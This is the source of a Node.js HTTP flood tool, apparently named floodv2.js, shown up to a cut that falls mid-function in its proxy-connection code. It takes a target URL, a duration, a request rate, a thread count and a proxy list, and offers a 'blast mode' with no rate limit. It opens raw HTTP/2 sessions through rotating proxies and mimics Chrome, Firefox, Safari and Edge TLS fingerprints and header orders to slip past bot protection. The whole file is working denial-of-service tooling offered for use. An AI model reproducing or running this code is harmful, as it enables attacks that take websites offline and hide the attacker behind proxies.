const net = require('net');
const tls = require('tls');
const HPACK = require('hpack');
const cluster = require('cluster');
const fs = require('fs');
const os = require('os');
const crypto = require('crypto');
const { exec, execSync } = require('child_process');

const target = process.argv[2];
const time = process.argv[3];
const ratelimit = process.argv[4];
const threads = process.argv[5];
const proxyfile = process.argv[6];

const methodIndex = process.argv.indexOf('--method');
const reqmethod = (methodIndex !== -1 && methodIndex + 1 < process.argv.length)
    ? process.argv[methodIndex + 1].toUpperCase()
    : 'GET';

const httpVerIndex = process.argv.indexOf('--httpver');
const httpVerRaw = httpVerIndex !== -1 && httpVerIndex + 1 < process.argv.length
    ? process.argv[httpVerIndex + 1] : '2';
const httpVersionMode = httpVerRaw === 'mix' ? 'mix' : parseInt(httpVerRaw);

const debugMode = !process.argv.includes('--no-debug');
const helpFlag = process.argv.includes('--help') || process.argv.includes('-h');
const isFull = process.argv.includes('--full');
const enableWarmup = process.argv.includes('--warmup');

const docss = `
Usage: node floodv2.js <target> <time> <rps> <threads> <proxyfile> [flags]

Required positional:
  <target>       URL. Must start with https:// or http://
  <time>         Duration in seconds.
  <rps>          Requests per second per session (ignored in --full).
  <threads>      Cluster worker count (1-256).
  <proxyfile>    Path to newline-delimited proxy list. Format: host:port

Core flag:
  --method <verb>      HTTP method. Default: GET. GET/POST/HEAD/OPTIONS.

Optional flags:
  --httpver <alpn>     ALPN: "h2" | "1" | "mix". Default: h2.
  --full               Blast mode: send max streams per tick, no rate throttle.
  --warmup             H1 warmup before H2 (adds 300-500ms per session).
  --no-debug           Disable live ticker.
  --help, -h           Print this help and exit.
`;

if (helpFlag) { console.log(docss); process.exit(0); }
if (!target || !time || !threads || !ratelimit || !proxyfile) {
    console.error('missing arguments. run: node ' + process.argv[1] + ' --help');
    process.exit(1);
}
if (!['GET', 'POST', 'HEAD', 'OPTIONS'].includes(reqmethod)) {
    console.error('Error: method must be GET/POST/HEAD/OPTIONS');
    process.exit(1);
}
if (!target.startsWith('https://') && !target.startsWith('http://')) {
    console.error('Error: protocol must be https:// or http://');
    process.exit(1);
}
if (isNaN(time) || time <= 0) { console.error('Error: invalid time'); process.exit(1); }
if (isNaN(threads) || threads <= 0 || threads > 256) { console.error('Error: invalid threads'); process.exit(1); }
if (isNaN(ratelimit) || ratelimit <= 0) { console.error('Error: invalid ratelimit'); process.exit(1); }

const url = new URL(target);
const targetPath = url.pathname + (url.search || '');
const targetPort = url.port || (url.protocol === 'https:' ? '443' : '80');
const useH2Possible = url.protocol === 'https:';

const proxy = fs.readFileSync(proxyfile, 'utf8').replace(/\r/g, '').split('\n').filter(Boolean);

let softLimit = 1024;
try { softLimit = parseInt(execSync('bash -c "ulimit -n"').toString().trim()) || 1024; } catch (_) {}
const MAX_CONNS = Math.min(30000, Math.max(100, Math.floor(softLimit / 2)));
const PROXY_CONN_CAP = 500;
const MAX_STREAMS_PER_SESSION = 256;
const SESSION_LIFETIME_MIN = 90000;
const SESSION_LIFETIME_MAX = 180000;

if (softLimit < 60000) {
    console.error('[!] ulimit -n = ' + softLimit + ', MAX_CONNS = ' + MAX_CONNS + '. Recommend: bash -c "ulimit -n 65535 && exec node ' + process.argv.slice(1).join(' ') + '"');
}

const PREFACE = 'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n';

let custom_table = 65535;
let custom_window = 6291456;
let custom_header = 262144;
let custom_update = 15663105;
let timer = 0;

const JA4_PROFILES = {
    chrome: {
        minVersion: 'TLSv1.2', maxVersion: 'TLSv1.3',
        ciphers: ['TLS_AES_128_GCM_SHA256', 'TLS_AES_256_GCM_SHA384', 'TLS_CHACHA20_POLY1305_SHA256', 'ECDHE-ECDSA-AES128-GCM-SHA256', 'ECDHE-RSA-AES128-GCM-SHA256', 'ECDHE-ECDSA-AES256-GCM-SHA384', 'ECDHE-RSA-AES256-GCM-SHA384', 'ECDHE-ECDSA-CHACHA20-POLY1305', 'ECDHE-RSA-CHACHA20-POLY1305', 'ECDHE-RSA-AES128-SHA', 'ECDHE-RSA-AES256-SHA', 'AES128-GCM-SHA256', 'AES256-GCM-SHA384', 'AES128-SHA', 'AES256-SHA'].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha512',
        ecdhCurve: 'X25519:P-256:P-384',
        alpn: ['h2', 'http/1.1'],
        headerOrder: [':method', ':authority', ':scheme', ':path', 'user-agent', 'accept', 'accept-encoding', 'accept-language', 'cache-control', 'priority', 'sec-ch-ua', 'sec-ch-ua-mobile', 'sec-ch-ua-platform', 'sec-ch-ua-platform-version', 'sec-fetch-dest', 'sec-fetch-mode', 'sec-fetch-site', 'sec-fetch-user', 'upgrade-insecure-requests', 'cookie', 'referer']
    },
    firefox: {
        minVersion: 'TLSv1.2', maxVersion: 'TLSv1.3',
        ciphers: ['TLS_AES_128_GCM_SHA256', 'TLS_CHACHA20_POLY1305_SHA256', 'TLS_AES_256_GCM_SHA384', 'ECDHE-ECDSA-AES128-GCM-SHA256', 'ECDHE-RSA-AES128-GCM-SHA256', 'ECDHE-ECDSA-CHACHA20-POLY1305', 'ECDHE-RSA-CHACHA20-POLY1305', 'ECDHE-ECDSA-AES256-GCM-SHA384', 'ECDHE-RSA-AES256-GCM-SHA384', 'ECDHE-ECDSA-AES256-SHA', 'ECDHE-ECDSA-AES128-SHA', 'ECDHE-RSA-AES128-SHA', 'ECDHE-RSA-AES256-SHA', 'AES128-GCM-SHA256', 'AES256-GCM-SHA384', 'AES128-SHA', 'AES256-SHA'].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:ecdsa_secp521r1_sha512:rsa_pss_rsae_sha512:rsa_pkcs1_sha512',
        ecdhCurve: 'X25519:P-256:P-384:P-521',
        alpn: ['h2', 'http/1.1'],
        headerOrder: [':method', ':path', ':authority', ':scheme', 'user-agent', 'accept', 'accept-language', 'accept-encoding', 'priority', 'te', 'sec-fetch-dest', 'sec-fetch-mode', 'sec-fetch-site', 'sec-fetch-user', 'upgrade-insecure-requests', 'cookie', 'referer']
    },
    safari: {
        minVersion: 'TLSv1.2', maxVersion: 'TLSv1.3',
        ciphers: ['TLS_AES_128_GCM_SHA256', 'TLS_AES_256_GCM_SHA384', 'TLS_CHACHA20_POLY1305_SHA256', 'ECDHE-ECDSA-AES256-GCM-SHA384', 'ECDHE-ECDSA-AES128-GCM-SHA256', 'ECDHE-ECDSA-CHACHA20-POLY1305', 'ECDHE-RSA-AES256-GCM-SHA384', 'ECDHE-RSA-AES128-GCM-SHA256', 'ECDHE-RSA-CHACHA20-POLY1305', 'ECDHE-ECDSA-AES256-SHA', 'ECDHE-ECDSA-AES128-SHA', 'ECDHE-RSA-AES256-SHA', 'ECDHE-RSA-AES128-SHA', 'AES256-GCM-SHA384', 'AES128-GCM-SHA256', 'AES256-SHA', 'AES128-SHA'].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384',
        ecdhCurve: 'X25519:P-256:P-384',
        alpn: ['h2', 'http/1.1'],
        headerOrder: [':method', ':scheme', ':path', ':authority', 'accept', 'accept-language', 'accept-encoding', 'user-agent', 'sec-fetch-dest', 'sec-fetch-mode', 'sec-fetch-site', 'cookie', 'referer']
    },
    edge: {
        minVersion: 'TLSv1.2', maxVersion: 'TLSv1.3',
        ciphers: ['TLS_AES_128_GCM_SHA256', 'TLS_AES_256_GCM_SHA384', 'TLS_CHACHA20_POLY1305_SHA256', 'ECDHE-ECDSA-AES128-GCM-SHA256', 'ECDHE-RSA-AES128-GCM-SHA256', 'ECDHE-ECDSA-AES256-GCM-SHA384', 'ECDHE-RSA-AES256-GCM-SHA384', 'ECDHE-ECDSA-CHACHA20-POLY1305', 'ECDHE-RSA-CHACHA20-POLY1305', 'ECDHE-RSA-AES128-SHA', 'ECDHE-RSA-AES256-SHA', 'AES128-GCM-SHA256', 'AES256-GCM-SHA384', 'AES128-SHA', 'AES256-SHA'].join(':'),
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha512',
        ecdhCurve: 'X25519:P-256:P-384',
        alpn: ['h2', 'http/1.1'],
        headerOrder: [':method', ':authority', ':scheme', ':path', 'user-agent', 'accept', 'accept-encoding', 'accept-language', 'cache-control', 'priority', 'sec-ch-ua', 'sec-ch-ua-mobile', 'sec-ch-ua-platform', 'sec-ch-ua-platform-version', 'sec-fetch-dest', 'sec-fetch-mode', 'sec-fetch-site', 'sec-fetch-user', 'upgrade-insecure-requests', 'cookie', 'referer']
    }
};

JA4_PROFILES.chrome.profileName = 'chrome';
JA4_PROFILES.firefox.profileName = 'firefox';
JA4_PROFILES.safari.profileName = 'safari';
JA4_PROFILES.edge.profileName = 'edge';

function pickJa4() {
    const r = Math.random();
    if (r < 0.60) return JA4_PROFILES.chrome;
    if (r < 0.80) return JA4_PROFILES.safari;
    if (r < 0.95) return JA4_PROFILES.edge;
    return JA4_PROFILES.firefox;
}

function getBrowserVersionForProfile(profileName) {
    if (profileName === 'firefox') return getRandomInt(128, 135);
    if (profileName === 'safari') return getRandomInt(17, 18);
    return getRandomInt(126, 136);
}

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }
function getRandomInt(min, max) { return Math.floor(Math.random() * (max - min + 1)) + min; }
function getRandomElement(arr) { return arr[Math.floor(Math.random() * arr.length)]; }

function encodeFrame(streamId, type, payload = '', flags = 0) {
    const frame = Buffer.alloc(9 + payload.length);
    frame.writeUInt32BE((payload.length << 8) | type, 0);
    frame.writeUInt8(flags, 4);
    frame.writeUInt32BE(streamId & 0x7FFFFFFF, 5);
    if (payload.length > 0) frame.set(payload, 9);
    return frame;
}

function encodeSettings(settings) {
    const data = Buffer.alloc(6 * settings.length);
    for (let i = 0; i < settings.length; i++) {
        data.writeUInt16BE(settings[i][0], i * 6);
        data.writeUInt32BE(settings[i][1], i * 6 + 2);
    }
    return data;
}

function absorbCookie(jar, setCookieVal) {
    const pair = String(setCookieVal).split(';')[0];
    const eq = pair.indexOf('=');
    if (eq > 0) jar.set(pair.slice(0, eq).trim(), pair.slice(eq + 1).trim());
}

const ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'ParserError', 'TimeoutError', 'JSONError', 'URLError', 'InvalidURL', 'ProxyError'];
const ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO', 'EAI_AGAIN', 'EHOSTDOWN', 'ENETRESET', 'ENETUNREACH', 'ENONET', 'ENOTCONN', 'ENOTFOUND', 'EAI_NODATA', 'EAI_NONAME', 'EADDRNOTAVAIL', 'EAFNOSUPPORT', 'EALREADY', 'EBADF', 'ECONNABORTED', 'EDESTADDRREQ', 'EDQUOT', 'EFAULT', 'EIDRM', 'EILSEQ', 'EINPROGRESS', 'EINTR', 'EINVAL', 'EIO', 'EISCONN', 'EMFILE', 'EMLINK', 'EMSGSIZE', 'ENAMETOOLONG', 'ENETDOWN', 'ENOBUFS', 'ENODEV', 'ENOENT', 'ENOMEM', 'ENOPROTOOPT', 'ENOSPC', 'ENOSYS', 'ENOTDIR', 'ENOTEMPTY', 'ENOTSOCK', 'EOPNOTSUPP', 'EPERM', 'EPROTONOSUPPORT', 'ERANGE', 'EROFS', 'ESHUTDOWN', 'ESPIPE', 'ESRCH', 'ETIME', 'ETXTBSY', 'EXDEV', 'UNKNOWN', 'DEPTH_ZERO_SELF_SIGNED_CERT', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID'];

process.on('uncaughtException', function (e) {
    if (e && e.code && ignoreCodes.includes(e.code) || e && e.name && ignoreNames.includes(e.name)) return false;
}).on('unhandledRejection', function (e) {
    if (e && e.code && ignoreCodes.includes(e.code) || e && e.name && ignoreNames.includes(e.name)) return false;
}).on('warning', e => {
    if (e && e.code && ignoreCodes.includes(e.code) || e && e.name && ignoreNames.includes(e.name)) return false;
}).setMaxListeners(0);
require('events').EventEmitter.defaultMaxListeners = 0;

let statuses = {};

const proxyHealth = new Map();
const proxyBackoff = new Map();
const sessionTicketCache = new Map();
const sessionPool = new Map();

function ensureHealth(proxyKey) {
    if (!proxyHealth.has(proxyKey)) {
        proxyHealth.set(proxyKey, {
            ok: 0, fail: 0, lastFailAt: 0,
            blacklistedUntil: 0, activeConns: 0
        });
    }
    return proxyHealth.get(proxyKey);
}

function markProxyOk(proxyKey) {
    const h = ensureHealth(proxyKey);
    h.ok += 1;
    h.fail = Math.max(0, h.fail - 1);
}

function markProxyFail(proxyKey) {
    const h = ensureHealth(proxyKey);
    h.fail += 1;
    h.lastFailAt = Date.now();
    if (h.fail >= 5) {
        h.blacklistedUntil = Date.now() + 180000;
        h.fail = 0;
    }
    proxyBackoff.set(proxyKey, Date.now() + Math.min(15000, 500 * (h.fail + 1)));
}

function markProxyConnStart(proxyKey) {
    const h = ensureHealth(proxyKey);
    h.activeConns += 1;
}

function markProxyConnEnd(proxyKey) {
    const h = proxyHealth.get(proxyKey);
    if (h) h.activeConns = Math.max(0, h.activeConns - 1);
}

function buildContext(entry) {
    const cookieHeader = entry.jar.size > 0
        ? Array.from(entry.jar).map(([k, v]) => k + '=' + v).join('; ')
        : null;

    let referer = null;
    let secFetchSite = 'none';

    if (entry.requestCount === 0) {
        referer = Math.random() < 0.5 ? 'https://www.google.com/' : 'https://www.bing.com/';
        secFetchSite = 'cross-site';
    } else if (entry.lastUrl) {
        referer = entry.lastUrl;
        secFetchSite = 'same-origin';
    }

    let postBody = null;
    if (reqmethod === 'POST') {
        postBody = JSON.stringify({
            search: getRandomElement(['shoes', 'laptop', 'coffee', 'book', 'phone']),
            page: getRandomInt(1, 10)
        });
    }

    return {
        version: entry.browserVersion,
        referer, cookie: cookieHeader, secFetchSite, postBody
    };
}

function buildH2Headers(profileName, method, url, ctx) {
    const profile = JA4_PROFILES[profileName];
    const v = ctx.version;
    const edge = profileName === 'edge';
    const firefox = profileName === 'firefox';
    const safari = profileName === 'safari';

    const fields = {
        ':method': method,
        ':authority': url.hostname,
        ':scheme': 'https',
        ':path': url.pathname + (url.search || '')
    };

    if (firefox) {
        fields['user-agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:' + v + '.0) Gecko/20100101 Firefox/' + v + '.0';
        fields['accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
        fields['accept-language'] = 'en-US,en;q=0.5';
        fields['accept-encoding'] = 'gzip, deflate, br, zstd';
        fields['priority'] = 'u=0';
        fields['te'] = 'trailers';
        fields['sec-fetch-dest'] = 'document';
        fields['sec-fetch-mode'] = 'navigate';
        fields['sec-fetch-site'] = ctx.secFetchSite;
        fields['sec-fetch-user'] = '?1';
        fields['upgrade-insecure-requests'] = '1';
    } else if (safari) {
        fields['accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
        fields['accept-language'] = 'en-US,en;q=0.9';
        fields['accept-encoding'] = 'gzip, deflate, br';
        fields['user-agent'] = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/' + v + '.0 Safari/605.1.15';
        fields['sec-fetch-dest'] = 'document';
        fields['sec-fetch-mode'] = 'navigate';
        fields['sec-fetch-site'] = ctx.secFetchSite;
    } else {
        fields['user-agent'] = edge
            ? 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/' + v + '.0.0.0 Safari/537.36 Edg/' + v + '.0.0.0'
            : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/' + v + '.0.0.0 Safari/537.36';
        fields['accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';
        fields['accept-encoding'] = 'gzip, deflate, br, zstd';
        fields['accept-language'] = 'en-US,en;q=0.9';
        fields['cache-control'] = 'max-age=0';
        fields['priority'] = 'u=0, i';
        fields['sec-ch-ua'] = edge
            ? '"Not?A_Brand";v="99", "Chromium";v="' + v + '", "Microsoft Edge";v="' + v + '"'
            : '"Not?A_Brand";v="99", "Chromium";v="' + v + '", "Google Chrome";v="' + v + '"';
        fields['sec-ch-ua-mobile'] = '?0';
        fields['sec-ch-ua-platform'] = '"Windows"';
        fields['sec-ch-ua-platform-version'] = '"15.0.0"';
        fields['sec-fetch-dest'] = 'document';
        fields['sec-fetch-mode'] = 'navigate';
        fields['sec-fetch-site'] = ctx.secFetchSite;
        fields['sec-fetch-user'] = '?1';
        fields['upgrade-insecure-requests'] = '1';
    }

    if (ctx.referer) fields['referer'] = ctx.referer;
    if (ctx.cookie) fields['cookie'] = ctx.cookie;

    if (method === 'POST' && ctx.postBody) {
        fields['content-type'] = 'application/json';
        fields['content-length'] = String(Buffer.byteLength(ctx.postBody));
    }

    const ordered = [];
    for (const key of profile.headerOrder) {
        if (fields[key] !== undefined && fields[key] !== null) {
            ordered.push([key, fields[key]]);
        }
    }
    return ordered;
}

function buildH1Request(profileName, method, host, path, version, ctx) {
    const edge = profileName === 'edge';
    const firefox = profileName === 'firefox';
    const safari = profileName === 'safari';
    const v = version;

    let ua, accept, acceptLang, acceptEnc, secChUa, secChUaMobile, secChUaPlatform, secChUaPlatformVer;

    if (firefox) {
        ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:' + v + '.0) Gecko/20100101 Firefox/' + v + '.0';
        accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
        acceptLang = 'en-US,en;q=0.5';
        acceptEnc = 'gzip, deflate, br, zstd';
        secChUa = null;
    } else if (safari) {
        ua = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/' + v + '.0 Safari/605.1.15';
        accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
        acceptLang = 'en-US,en;q=0.9';
        acceptEnc = 'gzip, deflate, br';
        secChUa = null;
    } else {
        ua = edge
            ? 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/' + v + '.0.0.0 Safari/537.36 Edg/' + v + '.0.0.0'
            : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/' + v + '.0.0.0 Safari/537.36';
        accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';
        acceptLang = 'en-US,en;q=0.9';
        acceptEnc = 'gzip, deflate, br, zstd';
        secChUa = edge
            ? '"Not?A_Brand";v="99", "Chromium";v="' + v + '", "Microsoft Edge";v="' + v + '"'
            : '"Not?A_Brand";v="99", "Chromium";v="' + v + '", "Google Chrome";v="' + v + '"';
        secChUaMobile = '?0';
        secChUaPlatform = '"Windows"';
        secChUaPlatformVer = '"15.0.0"';
    }

    let h = method + ' ' + path + ' HTTP/1.1\r\n';
    h += 'Host: ' + host + '\r\n';
    h += 'User-Agent: ' + ua + '\r\n';
    h += 'Accept: ' + accept + '\r\n';
    h += 'Accept-Language: ' + acceptLang + '\r\n';
    h += 'Accept-Encoding: ' + acceptEnc + '\r\n';
    h += 'Cache-Control: max-age=0\r\n';
    if (secChUa) {
        h += 'sec-ch-ua: ' + secChUa + '\r\n';
        h += 'sec-ch-ua-mobile: ' + secChUaMobile + '\r\n';
        h += 'sec-ch-ua-platform: ' + secChUaPlatform + '\r\n';
        h += 'sec-ch-ua-platform-version: ' + secChUaPlatformVer + '\r\n';
    }
    h += 'Sec-Fetch-Dest: document\r\n';
    h += 'Sec-Fetch-Mode: navigate\r\n';
    h += 'Sec-Fetch-Site: ' + ctx.secFetchSite + '\r\n';
    h += 'Sec-Fetch-User: ?1\r\n';
    h += 'Upgrade-Insecure-Requests: 1\r\n';
    if (ctx.cookie) h += 'Cookie: ' + ctx.cookie + '\r\n';
    if (ctx.referer) h += 'Referer: ' + ctx.referer + '\r\n';
    if (method === 'POST' && ctx.postBody) {
        h += 'Content-Type: application/json\r\n';
        h += 'Content-Length: ' + Buffer.byteLength(ctx.postBody) + '\r\n';
    }
    h += '\r\n';
    if (method === 'POST' && ctx.postBody) h += ctx.postBody;
    return Buffer.from(h, 'binary');
}

function parseH1Response(buf) {
    const headerEnd = buf.indexOf('\r\n\r\n');
    if (headerEnd === -1) return null;

    const headerStr = buf.slice(0, headerEnd).toString();
    const lines = headerStr.split('\r\n');
    const statusLine = lines[0];
    const statusMatch = statusLine.match(/HTTP\/\d\.\d (\d+)/);
    const status = statusMatch ? parseInt(statusMatch[1]) : 0;

    let contentLen = 0;
    let isChunked = false;
    const setCookies = [];

    for (let i = 1; i < lines.length; i++) {
        const line = lines[i];
        const colonIdx = line.indexOf(':');
        if (colonIdx === -1) continue;
        const name = line.slice(0, colonIdx).trim().toLowerCase();
        const val = line.slice(colonIdx + 1).trim();
        if (name === 'content-length') contentLen = parseInt(val) || 0;
        if (name === 'transfer-encoding' && val.toLowerCase().includes('chunked')) isChunked = true;
        if (name === 'set-cookie') setCookies.push(val);
    }

    if (status === 204 || status === 304) contentLen = 0;

    if (isChunked) {
        const bodyEnd = buf.indexOf('\r\n0\r\n\r\n', headerEnd);
        if (bodyEnd === -1) {
            const bodyEnd2 = buf.indexOf('\r\n0\r\n', headerEnd);
            if (bodyEnd2 === -1) return null;
            return { status, setCookies, body: buf.slice(headerEnd + 4, bodyEnd2).toString(), remaining: buf.slice(bodyEnd2 + 5) };
        }
        return { status, setCookies, body: buf.slice(headerEnd + 4, bodyEnd).toString(), remaining: buf.slice(bodyEnd + 7) };
    }

    if (buf.length < headerEnd + 4 + contentLen) return null;

    const body = buf.slice(headerEnd + 4, headerEnd + 4 + contentLen).toString();
    const remaining = buf.slice(headerEnd + 4 + contentLen);
    return { status, setCookies, body, remaining };
}

function cleanupSession(entry) {
    if (entry.dead) return;
    entry.dead = true;
    if (entry.pingTimer) clearInterval(entry.pingTimer);
    try { if (entry.tlsSocket) entry.tlsSocket.destroy(); } catch (_) {}
    try { if (entry.netSocket) entry.netSocket.destroy(); } catch (_) {}
    markProxyConnEnd(entry.proxyKey);

    const arr = sessionPool.get(entry.proxyKey);
    if (arr) {
        const idx = arr.indexOf(entry);
        if (idx >= 0) arr.splice(idx, 1);
        if (arr.length === 0) sessionPool.delete(entry.proxyKey);
    }
}

function gracefulClose(entry) {
    if (entry.dead) return;
    try {
        const goaway = Buffer.alloc(8);
        goaway.writeUInt32BE(entry.streamId - 2, 0);
        goaway.writeUInt32BE(0, 4);
        entry.tlsSocket.write(encodeFrame(0, 7, goaway, 0));
    } catch (_) {}
    setTimeout(() => cleanupSession(entry), 500);
}

function processFrames(entry) {
    while (entry.buffer.length >= 9) {
        const lengthAndType = entry.buffer.readUInt32BE(0);
        const length = lengthAndType >> 8;
        const type = lengthAndType & 0xFF;
        const flags = entry.buffer.readUInt8(4);
        const streamId = entry.buffer.readUInt32BE(5) & 0x7FFFFFFF;

        if (entry.buffer.length < 9 + length) return;

        let payload = entry.buffer.slice(9, 9 + length);
        entry.buffer = entry.buffer.slice(9 + length);

        if ((flags & 0x8) && payload.length > 0) {
            const padLen = payload[0];
            payload = payload.slice(1, payload.length - padLen);
        }
        if ((flags & 0x20) && payload.length >= 5) {
            payload = payload.slice(5);
        }

        entry.connWindow -= length;

        if (type === 4 && flags === 0) {
            for (let i = 0; i + 6 <= payload.length; i += 6) {
                const id = payload.readUInt16BE(i);
                const val = payload.readUInt32BE(i + 2);
                if (id === 3) entry.remoteMaxStreams = val || 100;
            }
            try { entry.tlsSocket.write(encodeFrame(0, 4, Buffer.alloc(0), 1)); } catch (_) {}
            entry.settingsReceived = true;
            while (entry.settingsWaiters.length) {
                const w = entry.settingsWaiters.shift();
                w();
            }
        } else if (type === 8) {
            if (payload.length >= 4) {
                const inc = payload.readUInt32BE(0);
                if (streamId === 0) entry.connWindow += inc;
            }
        } else if (type === 1) {
            try {
                const decoded = entry.hpack.decode(payload);
                const statusEntry = decoded.find(x => x[0] === ':status');
                if (statusEntry) {
                    const code = statusEntry[1];
                    if (debugMode) {
                        if (!statuses[code]) statuses[code] = 0;
                        statuses[code]++;
                    }
                    const setCookies = decoded.filter(x => x[0] === 'set-cookie');
                    for (let i = 0; i < setCookies.length; i++) {
                        absorbCookie(entry.jar, setCookies[i][1]);
                    }
                }
            } catch (_) {}
            if (flags & 0x1) entry.inFlight = Math.max(0, entry.inFlight - 1);
        } else if (type === 0) {
            if (flags & 0x1) entry.inFlight = Math.max(0, entry.inFlight - 1);
        } else if (type === 3) {
            entry.inFlight = Math.max(0, entry.inFlight - 1);
        } else if (type === 6) {
            if (flags & 0x1) {
                const pkey = payload.toString('hex');
                entry.pendingPings.delete(pkey);
            }
        } else if (type === 7) {
            if (debugMode) {
                if (!statuses['GOAWAY']) statuses['GOAWAY'] = 0;
                statuses['GOAWAY']++;
            }
            cleanupSession(entry);
            return;
        }
    }

    if (entry.connWindow < entry.connWindowInitial * 0.5) {
        const inc = entry.connWindowInitial - entry.connWindow;
        const wb = Buffer.alloc(4);
        wb.writeUInt32BE(inc, 0);
        try { entry.tlsSocket.write(encodeFrame(0, 8, wb, 0)); } catch (_) {}
        entry.connWindow += inc;
    }
}

function initH2Session(tlsSocket, netSocket, proxyStr, profile) {
    const entry = {
        tlsSocket, netSocket,
        proxyKey: proxyStr,
        hpack: new HPACK(),
        streamId: 1,
        buffer: Buffer.alloc(0),
        lastUsed: Date.now(),
        inFlight: 0,
        remoteMaxStreams: 100,
        connWindow: 15663105,
        connWindowInitial: 15663105,
        pendingPings: new Map(),
        dead: false,
        jar: new Map(),
        browserProfile: profile,
        browserVersion: getBrowserVersionForProfile(profile.profileName),
        requestCount: 0,
        lastUrl: null,
        alpnProtocol: 'h2',
        createdAt: Date.now(),
        lifetime: getRandomInt(SESSION_LIFETIME_MIN, SESSION_LIFETIME_MAX),
        pingTimer: null,
        settingsReceived: false,
        settingsWaiters: [],
        warmed: false
    };

    entry.hpack.setTableSize(4096);

    const updateWindow = Buffer.alloc(4);
    updateWindow.writeUInt32BE(custom_update, 0);

    const frames = [
        Buffer.from(PREFACE, 'binary'),
        encodeFrame(0, 4, encodeSettings([
            [1, custom_header],
            [2, 0],
            [3, 1000],
            [4, custom_window],
            [5, 16384],
            [6, custom_table]
        ])),
        encodeFrame(0, 8, updateWindow)
    ];

    tlsSocket.on('data', (chunk) => {
        entry.buffer = Buffer.concat([entry.buffer, chunk]);
        processFrames(entry);
    });

    tlsSocket.on('error', () => cleanupSession(entry));
    tlsSocket.on('close', () => cleanupSession(entry));
    netSocket.on('close', () => cleanupSession(entry));
    netSocket.on('error', () => cleanupSession(entry));

    tlsSocket.write(Buffer.concat(frames));

    const arr = sessionPool.get(proxyStr) || [];
    arr.push(entry);
    sessionPool.set(proxyStr, arr);
    markProxyConnStart(proxyStr);

    entry.pingTimer = setInterval(() => {
        if (entry.dead) return;
        const payload = crypto.randomBytes(8);
        const pkey = payload.toString('hex');
        entry.pendingPings.set(pkey, Date.now());
        try { tlsSocket.write(encodeFrame(0, 6, payload, 0)); } catch (_) {}
        setTimeout(() => {
            if (entry.pendingPings.has(pkey)) {
                entry.pendingPings.delete(pkey);
                cleanupSession(entry);
            }
        }, 20000);
    }, getRandomInt(25000, 40000));

    setTimeout(() => {
        if (!entry.dead) gracefulClose(entry);
    }, entry.lifetime);

    return entry;
}

async function openH2Session(proxyStr, profile) {
    return new Promise((resolve) => {
        const parts = proxyStr.split(':');
        const proxyHost = parts[0];
        const proxyPort = parts[1];
        if (!proxyPort || isNaN(proxyPort)) { resolve(null); return; }

        const backoffUntil = proxyBackoff.get(proxyStr);
        if (backoffUntil && Date.now() < backoffUntil) { resolve(null); return; }

        const netSocket = net.connect(Number(proxyPort), proxyHost);
        netSocket.setNoDelay(true);
        netSocket.setKeepAlive(true, 60000);
        netSocket.setTimeout(15000, () => netSocket.destroy());

        let settled = false;
        const settle = (v) => { if (!settled) { settled = true; resolve(v); } };

        const timeout = setTimeout(() => {
            try { netSocket.destroy(); } catch (_) {}
            markProxyFail(proxyStr);
            settle(null);
        }, 10000);

        netSocket.once('error', () => {
            clearTimeout(timeout);
            markProxyFail(proxyStr);
            settle(null);
        });

        netSocket.once('connect', () => {
            netSocket.write('CONNECT ' + url.hostname + ':' + targetPort + ' HTTP/1.1\r\nHost: ' + url.hostname + ':' + targetPort + '\r\nProxy-Connection: Keep-Alive\r\n\r\n');

            let connectBuf = Buffer.alloc(0);
            let connectDone = false;

            const onConnectData = (chunk) => {
                if (connectDone) return;
                connectBuf = Buffer.concat([connectBuf, chunk]);
                const idx = connectBuf.indexOf('\r\n\r\n');
                if (idx === -1) return;

                const headerStr = connectBuf.slice(0, idx).toString();
                if (!headerStr.includes(' 200')) {
                    clearTimeout(timeout);
